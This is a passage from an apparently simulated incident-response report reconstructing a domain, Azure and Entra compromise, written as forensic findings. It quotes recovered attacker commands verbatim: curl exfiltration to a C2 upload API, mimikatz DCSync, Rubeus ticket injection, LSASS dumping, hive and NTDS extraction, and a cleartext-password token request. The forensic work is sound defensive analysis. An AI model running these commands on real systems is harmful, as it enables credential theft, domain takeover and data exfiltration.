    `mk.exe lsadump::dcsync krbtgt`, `Rubeus asktgs /service:cifs/dc01`.
  - **Explicit-credential logons (4648):** `svc_settle` from `MizanPay` (web01) to dc01/fs01/ca01
    (19:39–20:33); `adm.r.cruz` from `r.cruz` (ws01) to dc01/web01/fs01; `SYSTEM → svc_settle` on ca01
    during Certify runs; `svc_deploy` at 23:54–00:01.
  `[EVID-040][EVID-041][EVID-042][EVID-043][EVID-046]`
- **Evidence:** `evidence/security_4662_replication.jsonl`; `evidence/security_adcs_4886_4887_4888.jsonl`;
  `evidence/security_kerberos_pkinit.jsonl`; `evidence/security_tgt_4768_4771.jsonl`;
  `evidence/security_4648_explicit.jsonl`; `evidence/sysmon_attacker_procs.jsonl`;
  `evidence/ps_attacker_scripts.jsonl`.
- **Timeline:** 19:47–19:50 refused/partial DCSync; 20:25 dc01 hive/LSASS/NTDS dump; 20:33 ESC1 issuance;
  20:55–20:56 full DCSync as SYSTEM; 21:03 PKINIT; 21:09–21:10 ca01 pass-the-ticket + `krbtgt` DCSync.
- **Impact:** Complete domain compromise; `krbtgt` yields Golden-Ticket capability.
- **Limitations:** Whether each dumped `.txt`/`.dmp` was fully parsed by the operator is not provable from
  telemetry; the DCSync success is evidenced by the 4662 access masks and the on-host command lines.

#### F20 — ca01 host logs capture the exact Kerberos-abuse chain
- **Assessment:** CONFIRMED (directly observed). **Confidence:** HIGH.
- **Description:** ca01's Security channel records the **verbatim command lines** the actor ran as
  `MIZAN\SYSTEM` after obtaining the ESC1 certificate — the on-host counterpart of the ELK DCSync.
- **Technical analysis:** `21:09:08` `powershell -NoProfile -ExecutionPolicy Bypass -File C:\Temp\job.ps1`
  (the RunCommand two-stage loader, F12). `21:09:10` `C:\Temp\Rubeus.exe ptt /ticket:C:\Temp\adm.kirbi`
  (inject the ESC1-forged PKINIT ticket). `21:09:11` `C:\Temp\mk.exe privilege::debug "lsadump::dcsync
  /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:krbtgt /authticket:C:\Temp\adm.kirbi"
  exit` — **DCSync of `krbtgt`** (Golden-Ticket material). `21:09:53`/`21:10:27` `Rubeus asktgs
  /service:cifs/dc01… /enctype:aes256 /ptt`. `23:09:36 → 23:10:51` four `net.exe use` mounts of
  `\\dc01\SYSVOL` and `\\10.10.1.15\Treasury` with the **cleartext `svc_settle` credential** (drives
  `Z:`/`Y:`). Supporting events: `4648` (LogonType 8) by `mzcadmin` from the provisioning script;
  `4886/4887` issuance; `5058/5059/5061` CA crypto operations. `[EVID-200][EVID-201][EVID-044]`
- **Evidence:** `evidence/ca01_host_process_events.txt` (4688); `evidence/ca01_cert_events.txt`;
  `evidence/prefetch_tools.txt`.
- **Impact:** Converts the "DCSync" inference into verbatim, timestamped attacker commands.
- **Limitations:** Host logs are from the ca01 triage collection; dc01's own `.evtx` was not collected
  (F18).

#### F18 — Host event-log corroboration; dc01 `.evtx` collection gap
- **Assessment:** CONFIRMED (corroborated). **Confidence:** HIGH.
- **Technical analysis:** dc01 has **zero `.evtx`** in its KAPE collection (`evtx=0`) — a **collection**
  gap, not a log gap: dc01's Security/Sysmon/PowerShell events still reach ELK via the agent. All other
  Windows hosts collected 195–204 `.evtx` each. ca01 `Security.evtx` records the full ESC1 chain at host
  level (four 4886/4887 pairs, requester `MIZAN\svc_settle`, template `MizanVPNUser`, `Process:
  Certify.exe`, serials `…0009`–`…000c`), and the `4898` template object dump proves the misconfiguration:
  `MizanVPNUser` sets `msPKI-Certificate-Name-Flag = 0x1` (`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) with
  `CT_FLAG_EXPORTABLE_KEY`, EKU Client Authentication, and an ACL allowing **`MIZAN\Domain Users` to
  Enroll**. A raw-token scan confirms attacker artefacts are physically present in the endpoint logs
  (`CUS-777777`, `artex_stage`, `Rubeus`, `Certify.exe`, `mk.exe`, `MizanPay-Deploy`, `job.ps1`,
  `svc_settle`, `adm.r.cruz`, and on web01 `artex.agenticir`/`37.27.52.19`). `[EVID-180][EVID-181][EVID-182]`
- **Evidence:** `evidence/windows_evtx_scan.txt`; `evidence/windows_evtx_attacker.txt`;
  `evidence/ca01_cert_events.txt`.
- **Impact:** Adds the **definitive** ESC1 evidence (template flags + issuance events with serials).
- **Limitations:** dc01's missing `.evtx` is the only triage blind spot, compensated by agent telemetry.

### 4.4 Azure Run Command and Directory Database Access

#### F5 — Azure Run Command abuse and domain-hash acquisition
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Description:** The actor abused the `MizanPay-Deploy` VM Contributor role to run SYSTEM-level
  PowerShell on the whole fleet, using it to dump hives/LSASS/NTDS and to run mimikatz/Certify/Rubeus.
- **Technical analysis:** The attacker service principal **`MizanPay-Deploy`** (appId
  `91327cda-a569-45cc-b2f2-1cf56d56ce05`, spId `782c556c-af34-415b-be50-660359cdeb8d`, role **Virtual
  Machine Contributor** on `rg-prod-compute`) executed **1,646 `runCommand` operations** (Sentinel
  in-window ≥18:46Z: **1,644 `RUNCOMMAND/ACTION`** + 2 `RUNCOMMAND/WRITE`) across
  the fleet — first `19:43:33` on WEB01 from `135.116.68.125`; last DC01 failure
  2026-12-07T01:17:18 (`VMExtensionProvisioningTimeout`). Per-host counts (started/completed): FS01
  534/540, WEB01 475/490, DC01 209/243, WS02 143/149, others smaller. **How the SP credential was
  obtained:** at **19:40:30Z** the web shell ran, as `IIS APPPOOL\MizanPay` (parent `w3wp.exe`),
  `findstr /s /i /m "MizanPay-Deploy" C:\inetpub\*.config … C:\AzureData\* …` — a targeted hunt for the
  SP secret on the compromised web host (LOLBIN sha256 `867816f8…`). The first SP ARM sign-in followed at
  19:42:02 and the first RunCommand at 19:43:33. RunCommand scripts land in
  `C:\Packages\Plugins\Microsoft.CPlat.Core.RunCommandWindows\1.1.23\Downloads\scriptNN.ps1` and run as
  `MIZAN\SYSTEM`. **Domain-hash acquisition (confirmed):** `reg save` SAM/SECURITY/SYSTEM
  (45,056/40,960/19,472,384 B) + `ntdsutil ifm create full C:\Temp\artx\ifm` ("IFM media created
  successfully") + `lsass.dmp` (181,334,899 B) on dc01 at 20:25, followed by DCSync (F4). NTDS.dit was
  then exposed via the `artx` SMB share and downloaded through the web shell (F8). `[EVID-050][EVID-052][EVID-053][EVID-054]`
- **Evidence:** `logs-azure.activitylogs-mizan.window.jsonl`; `evidence/ps_attacker_scripts.jsonl`;
  `evidence/sysmon_attacker_procs.jsonl`; `evidence/azure_runcommand.txt`.
- **Timeline:** 19:40:30 `findstr` SP-secret discovery; 19:42:02 SP sign-in; 19:43:33 first RunCommand;
  20:25 dc01 dump; 22:01–22:14 ws02 mimikatz; 01:17:18 last RunCommand failure.
- **Impact:** Fleet-wide SYSTEM execution; acquisition of the domain database and hashes.
- **Limitations:** Not all script output is retained; a few mimikatz runs returned "Access is denied" in
  their own stdout (a runtime failure, not a recorded block — see F13).

#### F12 — Azure Run Command — the operator's fleet-wide playbook
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Description:** The actor did **not** move laterally host-to-host; the `MizanPay-Deploy` SP issued
  Azure Run Command actions delivering a PowerShell script to **every VM**, executing as `MIZAN\SYSTEM`.
  A management-plane TTP (T1651) that needs no local credentials and leaves no SMB/WinRM trail.
- **Technical analysis:** **690 recovered event-4104 script bodies / 100 distinct `scriptNN` actions**
  reconstruct the campaign. Each `scriptNN.ps1` typically base64-writes its real payload to
  `C:\Temp\job.ps1` and executes it (two-stage loader). Phases:

| Phase | Scripts (first exec) | Hosts | What it did |
|---|---|---|---|
| Egress + staging probe | `script3` (18:00:13) | dc01, fs01, web01 | `curl … -F file=@C:\Temp\artex_stage\probe.txt -X POST https://artex.agenticir.si/api/workspace/upload?path=tasks/13/i172/exfil` — **explicit file exfil to the C2 upload API** |
| AD Connect / SCIM recon | `script4–12` (18:01–18:08) | dc01, fs01, web01 | `TrustSettings.xml`, provisioning-agent trace logs, `Microsoft.SCIM.Provisioning.Setup.msi`, MSI-table dump |
| Credential theft (domain) | `script14` (18:27), `script19` (20:25) | dc01, fs01, web01 | base64 `pth.bat` (pass-the-hash DA marker); `reg save hklm\{sam,security,system}`; `comsvcs.dll MiniDump lsass`; `ntdsutil … ifm create full`; `net share artx=…` |
| AD CS ESC1 → PKINIT | `script21–25`, `script31/36` | ca01, dc01, fs01, web01, ws03–ws07 | download `Certify.exe`/`Rubeus.exe`/`mk.exe` from `http://10.10.1.20/uploads/kyc/CUS-777777/`; `Certify request --template MizanVPNUser --subject CN=adm.r.cruz …`; `Rubeus asktgt … /ptt`; `mk.exe lsadump::dcsync …` |
| LDAP directory dump | `script29/30` (18:12) | all 8 hosts | `DirectorySearcher` dumping `sAMAccountName, userPrincipalName, description, info, scriptPath, comment, url, mail, ms-Mcs-AdmPwd` (this read `helpdesk.temp`'s plaintext password) |
| Browser/DPAPI cred theft | `script33–46` (21:02–21:18) | ws01–ws07 (+ dc01/fs01) | copies Edge `User Data\{Local State,Login Data,Cookies,Web Data,Preferences}`, `Microsoft\Protect\<SID>`, `Microsoft\Credentials`, `UsrClass.dat`, `Vault`, `OneDrive` → `C:\Temp\loot\…`, renamed `i230_<ws>__…`, uploaded via `put.ASHX` |
| Mimikatz / LSASS / hives | `script58/66/67/69/72/73/84–91` (18:11–20:07) | ws02 (+fs01, ws01) | `Add-MpPreference -ExclusionProcess mk2.exe`; `mk2.exe sekurlsa::logonpasswords|cloudap|tickets`, `lsadump::cache`; `comsvcs.dll MiniDump`; `reg save`; C# `MiniDumpWriteDump` variants |
| M365 / Entra abuse | `script49–65`, `script96` | fs01, ws02 (+web01) | ROPC token for `helpdesk.temp`/`adm.r.cruz`; `POST /applications/5e40f32a-…/addPassword` (SIM-Vendor) → `pentest-i251`; enumerate users/drive/SharePoint/groups; hunt CEO mailbox |
| Corporate data staging | `script95/98/99` (20:09–20:11) | fs01, web01 | copy `C:\CorpData\{Finance,HR,IT,Projects,Treasury}`, `mizan-core-etcd-2026-12-04.db`, `Finance_YearEnd_FY2025.zip`, `crm_full_export_2026-10-31.csv`, `mizanpay-config-backup-20251205.zip` |
| SMB share sweep | `script0–2`, `script16/17/18` | fs01, web01, dc01 | `New-SmbMapping … \\127.0.0.1\{IT,HR,Projects}` as `svc_settle`; copy `pap_connector_lib.dll`; map `\\10.10.1.10\{C$,SYSVOL,ADMIN$}` as `adm.r.cruz` |

  Distinct RunCommand actions per host: **fs01 100, dc01 49, web01 47, ws02 45, ws04 19, ws01 18, ws03 18,
  ca01 13, ws05 12, ws07 11, ws06 9** — i.e. **every VM** received attacker-issued SYSTEM commands.
  `[EVID-051][EVID-055][EVID-110]`
- **Evidence:** `evidence/runcommand_scripts.jsonl`; `evidence/runcommand_playbook.txt`;
  `evidence/runcommand_catalog.txt`; `evidence/runcommand_decoded_payloads.txt`;
  `logs-windows.powershell_operational` (4104); `logs-azure.activitylogs` (`RUNCOMMAND/ACTION`).
- **Impact:** The entire AD/K8s/Entra compromise and data theft was orchestrated from the Azure
  management plane — the single most consequential and least-SIEM-detected technique.
- **Limitations:** 690 of ~1,646 actions yielded recoverable 4104 bodies; the remainder are inferred from
  the Activity Log action count and per-host script numbering.

#### F24 — Azure control-plane validation of Run Command abuse
- **Assessment:** CONFIRMED (corroborates F5/F12). **Confidence:** HIGH.
- **Technical analysis:** Two independent control-plane sources agree. Sentinel `AzureActivity.jsonl`
  (6 Dec 02:00–7 Dec 08:00): 3,229 RunCommand-family records (**1,652 by SP `782c556c` / 1,577 by
  `cloudadmin`**), of which **3,125 are `runCommand/action`**. `activity-log/*.json`: 4,505 family records. Caller IPs:
  **`37.27.52.19` = 1,633 (C2)**, `5.30.164.213` = 1,583 (legitimate `cloudadmin` provisioning),
  `135.116.68.125` = 13. **Attack-window (≥18:46Z) = 1,644 `runCommand/action` (+ 2 `runCommand/write`
  = 1,646 runCommand-family), ALL by the `MizanPay-Deploy` SP — caller IPs `37.27.52.19` 1,631 /
  `135.116.68.125` 13** — first 19:43:33Z on web01. **Cleanup evidence:** 51
  `…/runcommands/{DELETE}` operations, and the collected ARM snapshot
  `azure-state/vm-run-commands.json` is **empty for every VM** — the actor deleted the RunCommand
  extension state after use, so only the Activity Log retains the abuse. `[EVID-240][EVID-241]`
- **Evidence:** `Azure Logs/activity-log/*.json`; `Azure Logs/law-mizan-soc/AzureActivity.jsonl`;
  `evidence/azure_runcommand.txt`; `Azure Logs/azure-state/mizan-{security,production}/vm-run-commands.json`.
- **Impact:** Confirms the fleet-wide SYSTEM execution was issued entirely by the compromised SP from the
  C2 IP, and that the actor cleaned up the extension state.
- **Limitations:** The `cloudadmin` RunCommand records are legitimate lab provisioning (caller IP
  `5.30.164.213`), distinct from the attacker's.

### 4.5 Credential Theft and Lateral Movement

#### F6 — ws01 credential theft and lateral movement
- **Assessment:** CONFIRMED (with one sub-element resolved as benign). **Confidence:** HIGH.
- **Technical analysis:** ws01 booted 18:09:57 (baseline); the actor's actions on ws01 are via RunCommand
  (`script74.ps1`, SYSTEM): `curl -o C:\artx\pp.jpg http://10.10.1.20/…` at 21:01:03 (downloading the
  web-shell-hosted payload). ws01 was **not** the primary credential-theft host: mimikatz
  `sekurlsa::logonpasswords/cloudap/cache/tickets` and hive/SAM theft ran on **ws02** (22:01–23:16) and
  **dc01** (20:25), and the LSASS dump on **web01** (19:41). **Suspicious scheduled tasks on ws01 —
  RESOLVED as benign:** the three `\IT\*` tasks are authored, registered and run entirely by
  **`MIZAN\r.cruz`** with `RunLevel LeastPrivilege`, `LogonType InteractiveToken`, and actions pointing
  at the user's **own** `C:\Users\r.cruz\Documents\IT-Tasks\` directory — not attacker-writable paths
  (`20:28:05` Patch reminder; `21:16:20` Disk space report; `23:02:42` GPO report). No attacker principal
  authored or ran them. **Lateral movement** (all observed, with explicit credentials): `net use R:
  \\10.10.1.10\artx /user:svc_settle …` from ws04 (23:15:28); `… /user:adm.r.cruz …` from ws04 (23:18:27);
  `sc \\10.10.1.10 query NTDS` from ws04 (23:19:22); ws02 `esentutl` via `wmiprvse` (23:16:20).
  `[EVID-060][EVID-061][EVID-062]`
- **Evidence:** `evidence/sysmon_attacker_procs.jsonl`; `logs-windows.sysmon_operational-mizan.window.jsonl`;
  `evidence/security_4697_4698_services.jsonl`; `evidence/security_4648_explicit.jsonl`.
- **Impact:** Credential theft concentrated on ws02/dc01/web01; lateral movement to dc01's `artx` share
  used recovered domain credentials.
- **Limitations:** ws01's payload staging is evidenced by the `curl` command line and Amcache/MFT records;
  the user `r.cruz` automation is excluded as benign on the basis of full task XML.

#### F14 — Fleet-wide browser / DPAPI credential theft
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Description:** A systematic, per-workstation credential harvest driven by RunCommand rather than
  hands-on roaming — an industrialised loop that scales the compromise beyond AD.
- **Technical analysis:** Targets: **all interactive workstations `ws01`–`ws07`** (`ws01`=`r.cruz`,
  `ws02`=`a.berg`, `ws03`=`d.okafor`, `ws05`=`p.silva`, `ws06`=`o.haddad`, `ws07`=`l.mansour`). Per host:
  Edge `User Data\Default\{Login Data, Cookies, Web Data, Local State, Preferences}`, DPAPI master keys
  under `AppData\Roaming\Microsoft\Protect\<SID>`, `AppData\{Local,Roaming}\Microsoft\Credentials`,
  `UsrClass.dat`, `Vault`, plus SAM/SYSTEM hives (via `esentutl /vss` and VSS reads). Staging/exfil:
  copied to `C:\Temp\push{,2,3}` / `C:\Temp\loot\<ws>` with a deterministic rename `i230_<wsNN>__<artifact>`
  and uploaded through the web shell `put.ASHX`. MDE flagged the browser-store copy on ws02/ws03 and the
  `esentutl` hive dump on ws02 ("Credential Dumping Via Esentutl"); ws03's `mk.exe` triggered "Defender
  detection bypass" — detected, never blocked. `[EVID-140][EVID-141][EVID-142]`
- **Evidence:** `evidence/runcommand_decoded_payloads.txt` (`script33`–`script46`, `script58/66/67/69/72/73`);
  `evidence/mde_highlights.txt`; `logs-windows.powershell_operational` (4104);
  `logs-microsoft_defender_endpoint.log`.
- **Impact:** Exfiltration of reusable browser sessions, cookies and saved passwords for the whole user
  base, enabling downstream access to third-party/SSO apps.
- **Limitations:** The exfiltrated artefacts are identified by path/rename convention; the actual browser
  stores are not parsed here.

#### F15 — Attacker tool execution confirmed on-disk (Prefetch + Amcache + Defender MPLog)
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Technical analysis:** dc01 — Prefetch last-run: `NTDSUTIL` **20:25:02**, `RUBEUS` **21:04**,
  `CERTIFY` **21:02**, `MK.EXE` **21:04**, `CERTUTIL`, `FINDSTR`, `WSMPROVHOST` **2026-12-07T00:01:03**;
  Amcache records `wsmprovhost.exe` at **2026-12-07T00:00:19**. web01 — Amcache records **`mk.exe` (sha1
  `e3b6ea8c46fa831cec6f235a5cf48b38a4ae8d69`)** executed **2026-12-06T19:59:52** from the web-shell drop
  directory. **Cross-host hash linkage:** `mk.exe` sha1 `e3b6ea8c…` / sha2 `61c0810a…` appears on **both**
  web01 (Amcache) and dc01 (`C:\Temp\mk.exe`, MPLog). Rubeus sha2 `aaeb69f9…`, Certify sha2 `19f8744d…`.
  `[EVID-150][EVID-151][EVID-152]`
- **Evidence:** `evidence/prefetch_tools.txt`; `evidence/windows_amcache.txt`;
  `evidence/dc01_defender_mplog.txt`; `evidence/windows_attacker_paths.txt`.
- **Impact:** Proves the tools were **executed on the endpoints**, not merely downloaded.
- **Limitations:** Prefetch is absent/unmatched on ws04; `Amcache.hve` absent on ca01/ws05.

#### F21 — fs01 Sysmon: cloud-admin ROPC, k8s API pivot, and share sweep — with a CONTRADICTION
- **Assessment:** PARTIALLY CONFIRMED / one sub-claim **CONTRADICTED**. **Confidence:** HIGH (command
  lines); the ROPC *credential validity* is **CONTRADICTED**.
- **Technical analysis:** fs01's Sysmon operational log records, as `NT AUTHORITY\SYSTEM`, the actual
  command lines behind the RunCommand payloads:
  - **23:57:58 — cloud-admin ROPC attempt.** `curl … -X POST -d
    client_id=…&scope=https://graph.microsoft.com/.default&grant_type=password&username=cloudadmin@mizanchain.onmicrosoft.com&password=… https://login.microsoftonline.com/074e3f93-…/oauth2/v2.0/token`,
    writing the result to `C:\Temp\i267\ropc.json`. This is strong on-host evidence of **intent** (a
    cleartext cloud-admin password in a curl ROPC grant).
  - **23:50–23:53 — Kubernetes API access from fs01.** `certutil -MergePFX` builds a client certificate,
    then `curl --cert cl.pfx:x -k … https://k8s.corp.mizanchain.com:6443/version`,
    `/apis/authentication.k8s.io/v1/selfsubjectreviews`, and **`/api/v1/namespaces/kyc/secrets`** — the k8s
    cluster pivot is **not limited to lnx01**.
  - **23:43 — share sweep.** `net.exe use \\10.10.1.15\{Finance,HR,IT,Projects}` with the cleartext
    `svc_settle` credential.
  - **23:55 — loot staging** (Sysmon EID 11): `C:\Temp\i267\loot\{…Finance…, …IT…Runbooks…, fy2025.zip,
    hr_oct.zip}`.
  - **CONTRADICTION:** the Entra sign-in logs show the `cloudadmin@mizanchain.onmicrosoft.com`
    password-grant attempts all returned **`50126` (invalid credentials)** — including the fs01 attempts
    from `135.116.68.125` at 23:56–23:57Z and the 22:33Z attempts from `37.27.52.19`. The password value used
    in the ROPC attempt was **not** the valid `cloudadmin` password, and the actor did **not** obtain a `cloudadmin`
    Graph token this way; the cloud identity actually used for the Entra escalation was the compromised
    **`adm.r.cruz`** (F25). `cloudadmin` RunCommand provisioning activity (F24) is legitimate and
    unrelated to this ROPC. `[EVID-210][EVID-211][EVID-212][EVID-213][EVID-213a]`
- **Evidence:** `evidence/fs01_sysmon_attacker_commands.txt`; `evidence/azure_entra_signins.txt`;
  `Azure Logs/entra-mizan/signIns-interactiveUser.jsonl`.
- **Impact:** Confirms a second k8s pivot path and the `svc_settle` share sweep; **corrects** the
  cloud-admin ROPC narrative.
- **Limitations:** The ROPC *attempt* is directly observed; its *success* is contradicted by the cloud
  sign-in logs. Both are preserved.

### 4.6 Entra ID Privilege Escalation

#### F7 — Entra ID Global Administrator escalation
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Technical analysis:** Ordered Entra audit operations (attacker-relevant): **20:59:48**
  `helpdesk.temp@mizanchain.com` (ip `37.27.52.19`) — `Create application – Certificates and secrets
  management` / `Add application` / `Add owner` / `Add service principal` for **`pentest-i200-test`**;
  **23:00:19** `adm.r.cruz@mizanchain.com` (ip `135.116.68.125`) `Add member to role`; **23:01:36**
  `adm.r.cruz` `Add member to role outside of PIM (permanent)` → **`Helpdesk Temp` added to Global
  Administrator**; **23:21:53** `adm.r.cruz` `Add member to role`; **23:22:02** `Update application /
  Update service principal` on **`SIM-Vendor Cloud Backup Connector (simulated)`**; **23:22:58**
  `adm.r.cruz` `Add member to role outside of PIM (permanent)` → **`Renzon Cruz (admin)` (user
  `281e5e83-…`) added to Global Administrator**; **23:24:43** `Update application – Certificates and
  secrets management` on `SIM-Vendor` (added credential `pentest-i251`). Sign-in corroboration:
  `37.27.52.19` = 265 sign-ins (e.costa 110 failures, adm.r.cruz 21, cloudadmin 5;
  `helpdesk.temp@mizanchain.com` 9 successes with `curl/7.88.1` from 20:59:36); `135.116.68.125` = 19
  sign-ins incl. `adm.r.cruz` successes; `MizanPay-Deploy` SP signed in 113× (19:42:02 → 00:05:03).
  `[EVID-070][EVID-071][EVID-072][EVID-073]`
- **Evidence:** `evidence/entra_audit_attacker.txt`; `logs-azure.auditlogs-mizan.window.jsonl`;
  `logs-azure.signinlogs-mizan.window.jsonl`; `logs-azure.graphactivitylogs-mizan.window.jsonl`.
- **Impact:** Tenant-wide administrative compromise plus a persistent credential-bearing backdoor app.
- **Limitations:** The attacker's first Entra foothold (`helpdesk.temp`) is explained by F25/F11#1.

#### F25 — Entra ID — recon, spray/lockout, permanent GA grants, and a second backdoored app
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Technical analysis:**
  - **Graph-API recon from the C2** (`IpAddress=37.27.52.19`): **20:55–21:00Z** enumeration of
    `applications`, `servicePrincipals`, `directoryRoles` + role **members**,
    `roleManagement/directory/estimateAccess`, `appRoleAssignedTo` and `oauth2PermissionGrants` across
    every tenant app (**4,377 `GET /servicePrincipals`**). Early calls return **403**, becoming **200**
    once `adm.r.cruz` was escalated.
  - **Credential spray + lockout** (User-Agent `curl/7.88.1` then `Python-urllib/3.12` from
    `37.27.52.19`): `e.costa@mizanchain.com` produced **99 failed sign-ins (error `50053` = account
    locked)** plus 21×`50126`, then the actor targeted `adm.r.cruz`, `cloudadmin`, `helpdesk.temp`,
    `r.cruz`, `j.doe`, `n.tanaka`, `h.larsen`. **`helpdesk.temp` succeeded (error 0) from
    `37.27.52.19`** — its plaintext AD-`Description` password (F11#1) gave the first Entra foothold.
  - **Attacker-created Entra application:** **20:59:48Z** `helpdesk.temp` `POST /applications` →
    **`pentest-i200-test`** (appId `89be0609-5f55-4950-8fd2-46cb9f2497e7`), then a password credential
    (`addPass` 200, **20:59:57**) and its service principal (**20:59:58**) — a persistent,
    credential-bearing backdoor app.
  - **Permanent Global Administrator grants (outside PIM):** `Add member to role outside of PIM` →
    **Global Administrator** for **`Helpdesk Temp` (`79c28bdb`)** and **`Renzon Cruz (admin)`
    (`281e5e83`)** at **23:01:36** and **23:22:58**, performed by `adm.r.cruz`. Final
    `roleAssignments.jsonl` confirms exactly three GA holders: `281e5e83`, `79c28bdb`, and `8a045aed`
    (Emergency Admin, pre-existing).
  - **Second backdoored application:** `adm.r.cruz` (ip `135.116.68.125`) executed `Update application –
    Certificates and secrets management` on **`SIM-Vendor Cloud Backup Connector (simulated)`** (appId
    `a79f1031`, id `5e40f32a`) at **23:22:02** and **23:24:43** — `POST /applications/5e40f32a…/addPass`
    (**403 before escalation → 200 after**). The vendor backup connector now carries an attacker
    credential.
  - **Posture weakness:** Conditional Access `Mizan - adm.r.cruz MFA except from lab office IP` is
    enabled — a lab-configured MFA exclusion for the very identity the actor abused.
  `[EVID-250][EVID-251][EVID-252][EVID-253]`
- **Evidence:** `Azure Logs/entra-mizan/directoryAudits.jsonl` (lines 392/418/765 = GA-outside-PIM;
  511–513 = app creation; 388–390/397 = SIM-Vendor secret updates); `entra-mizan/signIns-*.jsonl`;
  `entra-mizan-state/roleAssignments.jsonl`; `defender-xdr/hunting/{GraphAPIAuditEvents,EntraIdSignInEvents}.jsonl`;
  `evidence/azure_entra_audits.txt`; `evidence/azure_entra_recon.txt`.
- **Impact:** Tenant takeover with persistence; the `SIM-Vendor` connector holds mailbox/backup scope.
- **Limitations:** The `adm.r.cruz` MFA exclusion is a lab posture choice; it is noted for remediation.

### 4.7 Cloud Secret and Data Access

#### F26 — Key Vault, Azure Storage and Microsoft 365 — secret access and data egress
- **Assessment:** CONFIRMED (with one explicit negative). **Confidence:** HIGH.
- **Technical analysis:**
  - **Key Vault** (`AzureDiagnostics`, Category `AuditEvent`; vaults `kv-mizanpay-app`,
    `kv-mzc-ops-8dd530`): operations `SecretGet` 94, `SecretList` 66, `SecretSet` 13, `VaultPut` 1.
    Attacker reads include **`mizanpay-deploy-client`** (the deploy SP's client secret), **`mizanpay-backups-sas`**
    (the storage SAS) and **`app-mizanpay-db`** (the payments DB connection string, at `19:39:46Z` from
    `135.116.68.125` by appid `679f75ab` = web01 managed identity). The attacker read the very secrets
    that authorized the RunCommand and backup-storage stages.
  - **Azure Storage — six backup files downloaded:** account **`stmizanbackups`**, container `nightly/`;
    at **20:00:46–20:00:48Z the C2 (`37.27.52.19`) `GetBlob`'d exactly six blobs** via the **SAS**
    (`sp=rwlac`, `AuthenticationType=SAS`) — sizes 2,493 / 726 / 100,832 / 25,923 / 108,825 / 17,269
    bytes. The `mizanpay-backups-sas` secret is what the actor used.
  - **Microsoft 365:** `OfficeActivity` + Purview UAL + `CloudAppEvents` show the tenant-side IAM/M365
    echoes of the Entra actions (app/secret updates, `Set-Mailbox`, `Set-ConditionalAccessPolicy`,
    `O365SyncAdminUserPromotion`) attributed to Cloud Admin (IT), Helpdesk Temp, Renzon Cruz (admin) and
    `SIM-Vendor Cloud Backup Connector` — but **no mailbox-based exfiltration**.
  - **Explicit negative:** **no mail-forwarding and no inbox rule** — every one of the 19 mailboxes has
    `ForwardingSmtpAddress = null`, and the message-trace contains only Microsoft service/notification
    mail. `[EVID-260][EVID-261][EVID-262][EVID-263][EVID-264]`
- **Evidence:** `Azure Logs/law-mizan-soc/AzureDiagnostics.jsonl` (lines 127303–127305, 97803/97834/98868);
  `law-mizan-soc/StorageBlobLogs.jsonl` (lines 159257–159262); `law-mizan-soc/OfficeActivity.jsonl`;
  `m365-ual/ual.jsonl`; `m365-exchange/{mailboxes,message-trace}.json`; `evidence/azure_keyvault.txt`;
  `evidence/azure_storage_backups.txt`; `evidence/azure_m365.txt`.
- **Impact:** Chained cloud data theft; Microsoft 365 was **not** an exfiltration channel.
- **Limitations:** The content of the six backup blobs is not in the release; only their sizes/access are
  observed.

### 4.8 Exfiltration

#### F8 — Sensitive data access and exfiltration
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Technical analysis:**
  - **NTDS.dit exfiltration via web shell:** IIS `GET /uploads/kyc/CUS-777777/f.ASHX?p=\\10.10.1.10\artx\ifm\Active
    Directory\ntds.dit` → HTTP 200, **100,663,523 bytes** at `20:34:04Z` (IIS response framing; the
    transferred size measured on the wire and on disk is **100,663,296 B** — C-08/NF-08; the small
    difference is transfer framing, not a discrepancy) (plus **19,472,384 B** at 20:34:00 and repeated
    multi-MB reads 22:53–23:56).
  - **Domain secrets:** SAM/SECURITY/SYSTEM hives, `lsass.dmp`, NTDS.dit/IFM on dc01.
  - **Kubernetes payment secrets:** 9 payment secrets dumped from `payments` (incl. `settlement-ad`,
    `mizanpay-db`, `mizanpay-api-keys`).
  - **LDAP directory dump** to `/tmp/artx_all.txt` on lnx01.
  - **Egress to C2:** `logs-mizan_egress.proxy-mizan.window.jsonl` shows the C2 `artex.agenticir.si`
    reached by **k8s02**, **lnx01** and **web01** between **19:53 and 20:29** (37 TCP flows;
    `mode=deny verdict=allow`). The SOC proxy is a TCP/TLS passthrough, so its byte counters reflect only
    the ClientHello (~25 KB up / ~82 KB down); the payload is inside TLS and **not** visible to the proxy.
    Post-incident IR collection `31.97.59.174` = `velociraptor-client.agenticir.si` on ws02/ws03/ws06 at
    03:17–03:23 is benign.
  - **Exfil volume reconciliation (edge):** the Azure Application Gateway and IIS access logs agree —
    **~179 MiB served to the attacker** (AppGW `sentBytes` 187,528,687 B; IIS response body 186,922,321 B)
    over **137,329 requests**, driven by **`/uploads/kyc/CUS-777777/f.ASHX` = 151 MB served in 514
    requests**, plus `mk.exe` 4.07 MB, `Certify.exe` 996 KB, `Rubeus.exe` 474 KB,
    `backups/mizanpay_db_2026-11-30.sql` 218 KB, `/admin/Default.aspx` 22.5 MB. Upload/ingress to the
    attacker: AppGW `receivedBytes` 37.1 MB vs IIS request body 27.1 MB (~10 MB edge-overhead gap). The
    single largest response is **NTDS.dit 100,663,523 B** (20:34:04). On the wire, the `f.ASHX` responses
    attributed to the attacker total **148,482,215 B (~141.6 MiB)** (NF-09) — a subset of the edge total,
    consistent once transfer framing and non-`f.ASHX` URIs are accounted for.
  - **Remote exfiltration detections (MDE):** "Remote exfiltration activity" fired on web01 (2,069
    events) and lnx01 (T1041/T1048/T1567/T1570).
  - **Staged corpora (from `script95/99`):** `C:\CorpData\{Finance,HR,IT,Projects,Treasury}` (incl.
    `Q4-2026-budget.csv`, `vendor-payments-nov.csv`, `salaries-2026.csv`, `roadmap-2027.md`),
    `CorpData\Backups\k8s\mizan-core-etcd-2026-12-04.db`, `Finance_YearEnd_FY2025.zip`,
    `crm_full_export_2026-10-31.csv`, `ProgramData\MizanChain\records\*`, and `mizanpay Config_Backup`
    archives (`.env.production`, `connectionStrings.backup.config`, `payment-partners.json`,
